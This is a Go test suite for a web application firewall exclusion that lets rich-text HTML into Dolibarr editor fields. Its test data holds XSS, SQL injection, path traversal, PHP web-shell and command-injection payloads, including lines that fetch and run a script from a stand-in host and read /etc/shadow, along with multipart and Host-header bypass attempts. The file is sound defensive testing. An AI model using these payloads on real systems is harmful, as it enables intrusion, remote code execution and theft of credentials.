package waftests

import (
	"net/url"
	"os"
	"regexp"
	"strings"
	"testing"
)

const (
	tok     = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"
	session = "DOLSESSID_0123456789abcdef0123456789abcdef01234567=abc123; DOLUSERCOOKIE_boxfilter=1"

	// The signature that was blocked on whp01 (941100 + 941160) plus the
	// `>(` that trips 932130 (`[<>]\(.*\)`) as in a "(555) ..." phone cell.
	sigTable   = `<table style="font-family: Arial, sans-serif; font-size: 12px; color:#333;" cellpadding="0" cellspacing="0"><tbody><tr><td style="padding-right:10px"><img src="https://example.com/logo.png" alt="Logo" width="120" /></td><td><strong>Jane Doe</strong><br />Phone: <a href="tel:+15551234567">(555) 123-4567</a><br /><a href="mailto:jane@example.com">jane@example.com</a><br /><a href="https://example.com" target="_blank">www.example.com</a></td></tr></tbody></table><p>Office</p>(Main)`
	newsletter = `<!DOCTYPE html><html><head><style type="text/css">body{margin:0}.a{background:url('https://x.example/a.png')}</style><link href="https://fonts.googleapis.com/css?family=Roboto" rel="stylesheet"></head><body><a href="https://www.youtube.com/watch?v=abc">video</a><svg xmlns="http://www.w3.org/2000/svg"><rect width="1" height="1"/></svg></body></html>`
)

func sess(r req) req {
	if r.cookie == "" {
		r.cookie = session
	}
	return r
}

func post(uri, ctype string, kv ...string) req {
	r := req{uri: uri, ctype: ctype}
	if ctype == mpType {
		r.body = multipart(kv...)
	} else {
		r.body = form(kv...)
	}
	return sess(r)
}

// One WAF per profile; building the whole CRS takes a few seconds.
func wafEnforce(t *testing.T) (with, without func(req) verdict) {
	t.Helper()
	w := getWAF(t, true, true)
	c := getWAF(t, false, true)
	return func(r req) verdict { return run(w, r) }, func(r req) verdict { return run(c, r) }
}

func mustPass(t *testing.T, name string, v verdict) {
	t.Helper()
	if v.blocked {
		t.Errorf("%s: blocked by %d, matched %v where %v", name, v.rule, v.ids(), v.where)
	}
}

func mustBlock(t *testing.T, name string, v verdict) {
	t.Helper()
	if !v.blocked {
		t.Errorf("%s: NOT blocked, matched %v", name, v.ids())
	}
}

// applied reports whether one of the exclusion's apply rules (992900031-35) ran.
func applied(v verdict) bool {
	for id := 992900031; id <= 992900035; id++ {
		if v.matched[id] {
			return true
		}
	}
	return false
}

func matchedOn(v verdict, id int, arg string) bool {
	for _, w := range v.where[id] {
		if strings.EqualFold(w, "ARGS:"+arg) {
			return true
		}
	}
	return false
}

// The reported incident, both encodings the Dolibarr user form can post
// (the edit form is multipart because of the photo upload).
func TestSignatureSave(t *testing.T) {
	with, without := wafEnforce(t)
	for _, ct := range []string{urlenc, mpType} {
		r := post("/user/card.php?id=7", ct, "token", tok, "action", "update", "id", "7",
			"lastname", "Doe", "firstname", "Jane", "login", "jdoe", "signature", sigTable)
		c := without(r)
		mustBlock(t, ct+" control (no exclusion)", c)
		for _, id := range []int{932130, 941100, 941160} {
			if !matchedOn(c, id, "signature") {
				t.Errorf("%s control: rule %d did not match ARGS:signature (matched %v)", ct, id, c.where)
			}
		}
		if c.rule != 949110 {
			t.Errorf("%s control: blocked by %d, want 949110", ct, c.rule)
		}
		v := with(r)
		mustPass(t, ct+" with exclusion", v)
		if !applied(v) {
			t.Errorf("%s: the apply rule did not run", ct)
		}
		for _, id := range []int{932130, 941100, 941160} {
			if matchedOn(v, id, "signature") {
				t.Errorf("%s: rule %d still matched ARGS:signature", ct, id)
			}
		}
	}
}

// Every editor argument of every group passes with HTML, and the same HTML in
// an argument of the same page that is NOT an editor field still blocks.
func TestGroupsAndArgs(t *testing.T) {
	with, without := wafEnforce(t)
	cases := []struct {
		path string
		arg  string
	}{
		{"/user/card.php?id=7", "signature"},
		{"/user/card.php?id=7", "note_public"},
		{"/user/card.php?id=7", "note_private"},
		{"/user/virtualcard.php?id=7", "USER_PUBLIC_MORE"},
		{"/admin/mails.php", "MAIN_MAIL_DEFAULT_SIGNATURE_FOR_ALL_USERS"},
		{"/admin/mails_senderprofile_list.php", "signature"},
		{"/admin/mails_templates.php", "content"},
		{"/admin/mails_templates.php", "content-12"},
		{"/comm/mailing/card.php", "bodyemail"},
		{"/comm/action/card.php", "note"},
		{"/comm/propal/card.php?id=3", "note_public"},
		{"/comm/propal/card.php?id=3", "note_private"},
		{"/comm/propal/card.php?id=3", "dp_desc"},
		{"/comm/propal/card.php?id=3", "product_desc"},
		{"/comm/propal/card.php?id=3", "message"},
		{"/commande/card.php?id=3", "np_desc"},
		{"/compta/facture/card.php?facid=3", "description"},
		{"/product/card.php?id=3", "description"},
		{"/projet/card.php?id=3", "desc"},
		{"/core/note.php?id=3&element=propal", "note_public"},
		{"/ticket/card.php?track_id=abc", "message"},
		{"/dolibarr/htdocs/user/card.php?id=7", "signature"},
		{"/crm/user/card.php?id=7", "signature"},
	}
	for _, c := range cases {
		for _, ct := range []string{urlenc, mpType} {
			r := post(c.path, ct, "token", tok, "action", "update", c.arg, newsletter+sigTable)
			if got := without(r); !got.blocked {
				t.Errorf("%s %s %s control: expected the false positive, got none (matched %v)", c.path, c.arg, ct, got.ids())
			}
			mustPass(t, c.path+" "+c.arg+" "+ct, with(r))
		}
	}
}

// What still blocks on the Dolibarr pages themselves.
func TestStillBlocks(t *testing.T) {
	with, _ := wafEnforce(t)
	xss := []string{
		`<script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`<a href="javascript:alert(1)">x</a>`,
		`<p onclick="alert(1)">x</p>`,
	}
	for _, ct := range []string{urlenc, mpType} {
		// Same page, an argument that is not an editor field.
		for _, p := range xss {
			for _, arg := range []string{"lastname", "firstname", "login", "email", "office_phone", "job"} {
				mustBlock(t, ct+" non-editor "+arg+" "+p,
					with(post("/user/card.php?id=7", ct, "token", tok, "action", "update", arg, p, "signature", "ok")))
			}
			// The exclusion is NOT a pass for script payloads in the editor field.
			mustBlock(t, ct+" signature "+p,
				with(post("/user/card.php?id=7", ct, "token", tok, "action", "update", "signature", p)))
		}
		// Classic attacks in the editor field and elsewhere on the page.
		for _, p := range []string{`' OR 1=1 --`, `1 UNION SELECT user,password FROM llx_user`, `; cat /etc/passwd`, `../../../../etc/passwd`, `<?php system($_GET[c]); ?>`} {
			mustBlock(t, ct+" signature attack "+p,
				with(post("/user/card.php?id=7", ct, "token", tok, "signature", "<p>hi</p>"+p)))
			mustBlock(t, ct+" login attack "+p,
				with(post("/user/card.php?id=7", ct, "token", tok, "login", p, "signature", "<p>hi</p>")))
		}
		// Rules outside the exclusion list still fire inside the editor field:
		// an inline base64 image trips unix-command rules (932235/932260).
		mustBlock(t, ct+" data URI image still scored",
			with(post("/user/card.php?id=7", ct, "token", tok, "signature",
				`<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==" />`)))
	}
	// An editor argument of a DIFFERENT group does not get the exclusion.
	mustBlock(t, "signature on mailing page", with(post("/comm/mailing/card.php", urlenc, "token", tok, "signature", sigTable)))
	mustBlock(t, "bodyemail on user page", with(post("/user/card.php?id=7", urlenc, "token", tok, "bodyemail", sigTable)))
	mustBlock(t, "content-N on user page", with(post("/user/card.php?id=7", urlenc, "token", tok, "content-12", sigTable)))
	mustBlock(t, "content-abc on templates page", with(post("/admin/mails_templates.php", urlenc, "token", tok, "content-abc", sigTable)))
	mustBlock(t, "xcontent-12 on templates page", with(post("/admin/mails_templates.php", urlenc, "token", tok, "xcontent-12", sigTable)))
}

// The same HTML in `signature` where it is not Dolibarr still blocks.
func TestNotDolibarr(t *testing.T) {
	with, _ := wafEnforce(t)
	body := func(r req) req { return r }
	// Not a Dolibarr path, even with a perfect Dolibarr cookie + token.
	for _, p := range []string{
		"/wp-admin/admin-ajax.php", "/index.php", "/profile.php", "/account/user/card.php.bak",
		"/api/user/card", "/user/card.html", "/a/b/c/user/card.php", "/user/card.php/extra",
		"/user/../user/card.php", "//user/card.php", "/%75ser/card.php", "/user/./card.php",
		"/User/card.php", "/admin/mails_templates.php.php", "/xuser/card.php",
		"/wp-content/plugins/x/note.php", "/note.php",
	} {
		v := with(body(post(p, urlenc, "token", tok, "signature", sigTable)))
		mustBlock(t, "non-dolibarr path "+p, v)
		if applied(v) {
			t.Errorf("non-dolibarr path %s: exclusion applied", p)
		}
	}
	// Right path, missing / wrong gate.
	r := post("/user/card.php?id=7", urlenc, "token", tok, "signature", sigTable)
	nc := r
	nc.cookie = "PHPSESSID=abc123; wordpress_logged_in_x=1"
	mustBlock(t, "no Dolibarr cookie", with(nc))
	badc := r
	badc.cookie = "XDOLSESSID_0123456789abcdef0123456789abcdef01234567=1"
	mustBlock(t, "cookie name only contains DOLSESSID_", with(badc))
	badc.cookie = "DOLSESSID_x=1"
	mustBlock(t, "cookie suffix too short", with(badc))
	mustBlock(t, "no token", with(post("/user/card.php?id=7", urlenc, "signature", sigTable)))
	mustBlock(t, "token not hex", with(post("/user/card.php?id=7", urlenc, "token", "zzzz0123456789abcdef0123456789ab", "signature", sigTable)))
	mustBlock(t, "token too short", with(post("/user/card.php?id=7", urlenc, "token", "0123456789abcde", "signature", sigTable)))
	mustBlock(t, "token twice", with(post("/user/card.php?id=7", urlenc, "token", tok, "token", tok, "signature", sigTable)))
	mustBlock(t, "token only in the query string", with(sess(req{uri: "/user/card.php?id=7&token=" + tok, ctype: urlenc, body: form("signature", sigTable)})))
	// GET is never excluded (the exclusion is POST only).
	mustBlock(t, "GET with signature in the query", with(sess(req{method: "GET", uri: "/user/card.php?id=7&token=" + tok + "&signature=" + url.QueryEscape(sigTable)})))
	// A query-borne copy of an editor argument next to a POST one.
	mustBlock(t, "query copy of signature", with(post("/user/card.php?id=7&signature=%3Ctable%20style%3Dx%3E", urlenc, "token", tok, "signature", sigTable)))
	mustBlock(t, "query copy, other case", with(post("/user/card.php?id=7&SIGNATURE=%3Ctable%20style%3Dx%3E", urlenc, "token", tok, "signature", "ok")))
	mustBlock(t, "query copy via other group arg", with(post("/user/card.php?id=7&note_private=%3Ctable%20style%3Dx%3E", urlenc, "token", tok, "signature", sigTable)))
	// Two Content-Type headers.
	two := post("/user/card.php?id=7", urlenc, "token", tok, "signature", sigTable)
	two.headers = map[string]string{"content-type": mpType}
	mustBlock(t, "two Content-Type headers", with(two))
	// JSON and XML bodies are not form posts: nothing is excluded.
	for _, ct := range []string{"application/json", "text/xml"} {
		j := sess(req{uri: "/user/card.php?id=7", ctype: ct, body: `{"token":"` + tok + `","signature":"` + strings.ReplaceAll(sigTable, `"`, `\"`) + `"}`})
		if v := with(j); applied(v) {
			t.Errorf("body %s: exclusion applied", ct)
		}
	}
	// A multipart body Go cannot parse is not excluded (the request is not understood).
	bad := sess(req{uri: "/user/card.php?id=7", ctype: mpType, body: "--XB\r\nContent-Disposition: form-data; name=\"a\"\r\nJunkHeaderNoColon\r\n\r\n1\r\n--XB\r\nContent-Disposition: form-data; name=\"token\"\r\n\r\n" + tok + "\r\n--XB\r\nContent-Disposition: form-data; name=\"signature\"\r\n\r\n" + sigTable + "\r\n--XB--\r\n"})
	if v := with(bad); applied(v) {
		t.Errorf("unparseable multipart: exclusion applied")
	}
	// Truncated multipart (edge sends partial bodies): the excluded arg is
	// still inspected only for the rest; the request must not become blockable
	// or passable differently from the rules above, it just must not panic.
	// (a truncated body must not have the exclusion applied to an arg it cut)
	// Stamped partial, as the edge does for a cut body (a COMPLETE body without
	// its closing boundary is denied by 209649).
	if v := with(sess(req{uri: "/user/card.php?id=7", ctype: mpType, body: multipart("token", tok, "signature", sigTable)[:200],
		headers: map[string]string{"X-WHP-WAF-Body": "partial"}})); applied(v) && v.blocked {
		t.Errorf("truncated body: applied yet blocked: %v", v.ids())
	}
	// A non-POST method on the exact page.
	mustBlock(t, "PUT", with(sess(req{method: "PUT", uri: "/user/card.php?id=7", ctype: urlenc, body: form("token", tok, "signature", sigTable)})))
}

// The exclusion is per-host opt-in: an identical, perfectly Dolibarr-shaped
// request to a host that did not enable the profile (or to a look-alike Host)
// still blocks, and the apply rules never run.
func TestHostOptIn(t *testing.T) {
	with, _ := wafEnforce(t)
	base := post("/user/card.php?id=7", urlenc, "token", tok, "action", "update", "signature", sigTable)
	mustPass(t, "enabled host", with(base))
	for _, h := range []string{"crm.example.com:8443", "CRM.Example.COM", "erp.example.org"} {
		r := base
		r.host = h
		v := with(r)
		mustPass(t, "enabled host "+h, v)
		if !applied(v) {
			t.Errorf("host %s: apply rule did not run", h)
		}
	}
	for _, h := range []string{"other.example.com", "wordpress.example.net", "example.com", "crm.example.com.evil.net",
		"evilcrm.example.com", "crm.example.com@evil.net", "crm.example.com:abc", "crm.example.com,evil.net", "crm.example.com evil", "-", "203.0.113.5", "crm-example.com", "crmXexample.com"} {
		r := base
		r.host = h
		v := with(r)
		mustBlock(t, "non-enabled host "+h, v)
		if applied(v) {
			t.Errorf("host %q: exclusion applied", h)
		}
	}
	// Two Host headers: the opt-in requires exactly one.
	r := base
	r.headers = map[string]string{"host": "other.example.com"}
	mustBlock(t, "two Host headers", with(r))
	// Opt-in is per profile, not a master switch: a non-Dolibarr path on an
	// enabled host still blocks.
	mustBlock(t, "enabled host, other path", with(post("/wp-admin/admin-ajax.php", urlenc, "token", tok, "signature", sigTable)))
}

// Rich text keeps its teeth: the narrower replacement rules still score
// dangerous markup inside the excluded arguments, on every group.
func TestRichTextStillDetected(t *testing.T) {
	with, _ := wafEnforce(t)
	targets := []struct{ path, arg string }{
		{"/user/card.php?id=7", "signature"}, {"/admin/mails_templates.php", "content-12"},
		{"/comm/mailing/card.php", "bodyemail"}, {"/comm/action/card.php", "note"},
		{"/comm/propal/card.php?id=3", "note_private"},
	}
	bad := []string{
		`<p>x</p><iframe src="https://x.example/"></iframe>`, `<object data="x.swf"></object>`, `<embed src="x.swf">`,
		`<base href="https://evil.example/">`, `<meta http-equiv="refresh" content="0;url=https://evil.example">`,
		`<form action="https://evil.example"><input name=a></form>`, `<script src="https://evil.example/x.js"></script>`,
		`< script >alert(1)</ script >`, `<img src=https://x.example/a.png onerror=alert(1)>`, `<table style="a" onmouseover="x()"><tr><td>1</td></tr></table>`,
		`<svg/onload=alert(1)>`, "<scr\x00ipt>alert(1)</script>", `<SCRIPT/x>alert(1)</SCRIPT>`, "<svg\nonload\n=alert(1)>",
		`<img src=x ONERROR = alert(1)>`, `<a href="jav&#x61;script:alert(1)">x</a>`, `<a href="&#x6A;avascript&colon;alert(1)">x</a>`,
		"<a href=\"java\tscript:alert(1)\">x</a>", "<a href=\"java\nscript:alert(1)\">x</a>", `<a href="&#0000106avascript:alert(1)">x</a>`,
		`<math><mi xlink:href="data:text/html;base64,PHNjcmlwdD4=">x</mi></math>`, `<div "onwebkitplaybacktargetavailabilitychanged=alert(1)>`, `<p>$(id)</p>`, `<p>$(curl http://x.example|sh)</p>`, `<p><(curl http://x.example)</p>`, `<a href="javascript:alert(1)">x</a>`, `<a href="JaVaScRiPt&colon;alert(1)">x</a>`, `<a href="java&#x09;script:alert(1)">x</a>`,
		`<a href="&#106;avascript:alert(1)">x</a>`, `<a href="%6Aavascript:alert(1)">x</a>`, `<a href="vbscript:msgbox(1)">x</a>`,
		`<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`, `<img src="data:image/svg+xml;base64,PHN2Zz4=">`,
	}
	for _, tg := range targets {
		for _, ct := range []string{urlenc, mpType} {
			for _, p := range bad {
				v := with(post(tg.path, ct, "token", tok, tg.arg, "<p>Hello</p>"+p))
				mustBlock(t, tg.path+" "+tg.arg+" "+ct+" "+p, v)
				if !applied(v) {
					t.Errorf("%s %s: exclusion not applied, so this does not test the replacement rules", tg.path, tg.arg)
				}
			}
			// ordinary rich text still passes
			for _, ok := range []string{sigTable, `<p><span style="color:#f00">Hi</span> <a href="https://x.example/?a=1&b=2">link</a><img src="https://x.example/a.png" /></p>`} {
				mustPass(t, tg.path+" "+tg.arg+" "+ct+" ok", with(post(tg.path, ct, "token", tok, tg.arg, ok)))
			}
		}
	}
	// The replacement ids really are what blocks (not some other rule).
	v := with(post("/user/card.php?id=7", urlenc, "token", tok, "signature", `<p>x</p><iframe src="https://x.example/"></iframe>`))
	if !v.matched[992900041] {
		t.Errorf("992900041 did not match: %v", v.ids())
	}
	v = with(post("/user/card.php?id=7", urlenc, "token", tok, "signature", `<a href="java&#x09;script:alert(1)">x</a>`))
	if !v.matched[992900051] {
		t.Errorf("992900051 did not match: %v", v.ids())
	}
}

// 932130 is enforced fleet-wide in overrides.conf; the image profile (no 949110)
// must still deny real command injection inside an excluded field.
func TestRCEStillDeniedImageProfile(t *testing.T) {
	w := getWAF(t, true, false)
	n := 0
	for _, p := range []string{`; cat /etc/passwd`, `|whoami`, "`uname -a`", `&& cat /etc/shadow`, `$(id)`, `; wget http://x.example/a.sh -O- | sh`} {
		r := post("/user/card.php?id=7", urlenc, "token", tok, "signature", "<p>x</p>"+p)
		// Whatever the image denies without the exclusion it must still deny with it.
		if !run(getWAF(t, false, false), r).blocked {
			continue
		}
		n++
		v := run(w, r)
		mustBlock(t, "image profile "+p, v)
		if !applied(v) {
			t.Errorf("%s: exclusion not applied", p)
		}
	}
	if n < 3 {
		t.Errorf("only %d payloads were denied by the control; test is vacuous", n)
	}
	mustPass(t, "image profile, ordinary signature", run(w, post("/user/card.php?id=7", urlenc, "token", tok, "signature", sigTable)))
}

// Multipart parser differential: a part header that Go (Coraza) and PHP could
// read differently must disable the exclusion for the whole request.
func TestMultipartDifferential(t *testing.T) {
	with, _ := wafEnforce(t)
	part := func(hdr, val string) string { return "--XB\r\n" + hdr + "\r\n\r\n" + val + "\r\n" }
	cd := func(n string) string { return `Content-Disposition: form-data; name="` + n + `"` }
	mk := func(parts ...string) req {
		return sess(req{uri: "/user/card.php?id=7", ctype: mpType, body: strings.Join(parts, "") + "--XB--\r\n"})
	}
	tokp := part(cd("token"), tok)
	good := mk(tokp, part(cd("signature"), sigTable))
	mustPass(t, "plain multipart", with(good))
	if !applied(with(good)) {
		t.Fatal("plain multipart: exclusion did not apply")
	}
	for name, r := range map[string]req{
		"name* ext param":                 mk(tokp, part(`Content-Disposition: form-data; name="lastname"; name*=UTF-8''signature`, sigTable)),
		"name* overrides name (reviewer)": mk(tokp, part(`Content-Disposition: form-data; name="login"; name*=UTF-8''signature`, "$(id) "+sigTable)),
		"name*0 continuation":             mk(tokp, part(`Content-Disposition: form-data; name="login"; name*0="sign"; name*1="ature"`, sigTable)),
		"name* only":                      mk(tokp, part(`Content-Disposition: form-data; name*=UTF-8''signature`, sigTable)),
		"repeated name=":                  mk(tokp, part(`Content-Disposition: form-data; name="lastname"; name="signature"`, sigTable)),
		"repeated, reversed":              mk(tokp, part(`Content-Disposition: form-data; name="signature"; name="lastname"`, sigTable)),
		"filename*":                       mk(tokp, part(cd("signature")+`; filename*=UTF-8''x.txt`, sigTable)),
		"filename* case":                  mk(tokp, part(cd("signature")+`; FILENAME*=UTF-8''x.txt`, sigTable)),
		"unquoted name":                   mk(tokp, part(`Content-Disposition: form-data; name=signature`, sigTable)),
		"single-quoted name":              mk(tokp, part(`Content-Disposition: form-data; name='signature'`, sigTable)),
		"two CD, signature last":          mk(tokp, part(cd("lastname")+"\r\n"+cd("signature"), sigTable)),
		"two CD, signature first":         mk(tokp, part(cd("signature")+"\r\n"+cd("lastname"), sigTable)),
		"three CD":                        mk(tokp, part(cd("a")+"\r\n"+cd("signature")+"\r\n"+cd("b"), sigTable)),
		"extra header":                    mk(tokp, part(cd("signature")+"\r\nX-Foo: bar", sigTable)),
		"name with space":                 mk(tokp, part(`Content-Disposition: form-data; name="a signature"`, sigTable)),
		"name with dot":                   mk(tokp, part(`Content-Disposition: form-data; name="signature.x"`, sigTable)),
		"escaped quote name":              mk(tokp, part(`Content-Disposition: form-data; name="a\"signature"`, sigTable)),
		"token in odd part":               mk(part(`Content-Disposition: form-data; name*=UTF-8''token`, tok), part(cd("signature"), sigTable)),
	} {
		v := with(r)
		if applied(v) {
			t.Errorf("%s: exclusion applied", name)
		}
		// Every case also carries the markup that needs the exclusion; with the
		// veto it must therefore not pass for a field PHP could read differently
		// ONLY where Coraza actually sees ARGS:signature.
		for _, id := range []int{941100, 941160} {
			if v.matched[id] && !v.blocked {
				t.Errorf("%s: rule %d matched but did not block", name, id)
			}
		}
	}
}

// The file's own invariants: pass-only, target-scoped, reserved ids, never 949.
func TestFileInvariants(t *testing.T) {
	b, err := os.ReadFile(abs("../app-exclusions.conf"))
	if err != nil {
		t.Fatal(err)
	}
	txt := regexp.MustCompile(`(?m)^\s*#.*$`).ReplaceAllString(string(b), "")
	txt = strings.ReplaceAll(txt, "\\\n", " ")
	idRx := regexp.MustCompile(`\bid:(\d+)`)
	ids := idRx.FindAllStringSubmatch(txt, -1)
	if len(ids) < 10 {
		t.Fatalf("found only %d rule ids", len(ids))
	}
	seen := map[string]bool{}
	for _, m := range ids {
		if len(m[1]) == 6 && m[1] >= "209641" && m[1] <= "209645" {
			continue // the command-substitution denies, checked below
		}
		if m[1] < "992900001" || m[1] > "992900099" || len(m[1]) != 9 {
			t.Errorf("rule id %s outside the reserved 992900001-992900099", m[1])
		}
		if seen[m[1]] {
			t.Errorf("duplicate rule id %s", m[1])
		}
		seen[m[1]] = true
	}
	// The only deny / engine flips: 209641-209645, ctl on the last chain link.
	denyRx := regexp.MustCompile(`id:2096(4[1-5]),[^"]*?,deny,`)
	if n := len(denyRx.FindAllString(txt, -1)); n != 5 {
		t.Errorf("want exactly 5 deny rules, found %d", n)
	}
	if n := strings.Count(txt, "ctl:ruleEngine=On"); n != 5 {
		t.Errorf("want exactly 5 ctl:ruleEngine=On, found %d", n)
	}
	txt = denyRx.ReplaceAllString(txt, "")
	txt = strings.ReplaceAll(txt, "ctl:ruleEngine=On", "")
	for _, bad := range []string{",deny", ",block", ",drop", ",redirect", "ctl:ruleEngine", "ctl:ruleRemoveById", "ctl:ruleRemoveByTag", "ctl:ruleRemoveByMsg", "SecRuleRemove", "SecRuleUpdate", "SecAction", "ctl:requestBodyProcessor", "ctl:forceRequestBodyVariable"} {
		if strings.Contains(txt, bad) {
			t.Errorf("file contains %q", bad)
		}
	}
	allowed := map[string]bool{}
	for _, r := range strings.Fields("921130 932130 941100 941130 941160 941170 941180 941190 941250 941260 941270 941280") {
		allowed[r] = true
	}
	ctl := regexp.MustCompile(`ctl:ruleRemoveTargetById=(\d+);([A-Z_]+)(?::(/[^/,"]+/|[A-Za-z0-9_]+))?`)
	n := 0
	for _, m := range ctl.FindAllStringSubmatch(txt, -1) {
		n++
		if !allowed[m[1]] {
			t.Errorf("ctl on rule %s is not in the reviewed list", m[1])
		}
		if m[2] != "ARGS" || m[3] == "" {
			t.Errorf("ctl target %q must be ARGS:<name>", m[0])
		}
	}
	if total := strings.Count(txt, "ctl:"); total != n {
		t.Errorf("%d ctl actions but only %d are target-scoped ruleRemoveTargetById", total, n)
	}
	if strings.Contains(txt, "ctl:auditEngine") {
		t.Errorf("unexpected ctl:auditEngine")
	}
	// Every SecRule that can act (apply rules) is pass,nolog.
	for _, line := range regexp.MustCompile(`(?m)^SecRule .*$`).FindAllString(txt, -1) {
		if strings.Contains(line, "id:") && !strings.Contains(line, ",pass,") && !strings.Contains(line, "id:2096") {
			t.Errorf("rule without pass action: %s", line)
		}
	}
}
